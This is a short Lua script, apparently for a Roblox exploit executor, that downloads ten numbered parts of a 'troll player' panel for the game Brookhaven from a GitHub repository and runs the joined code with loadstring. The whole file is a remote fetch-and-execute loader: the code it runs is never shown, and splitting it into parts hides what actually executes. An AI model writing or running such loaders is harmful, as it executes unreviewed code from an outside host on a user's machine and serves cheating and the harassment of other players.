local base = "https://raw.githubusercontent.com/mafioso09876567890-bot/painel-abraco-brookhaven/main/"
local partes = {}
for i = 1, 10 do
    partes[i] = game:HttpGet(base .. string.format("troll_player_luiz_v3_p%02d.txt", i))
end
loadstring(table.concat(partes))()
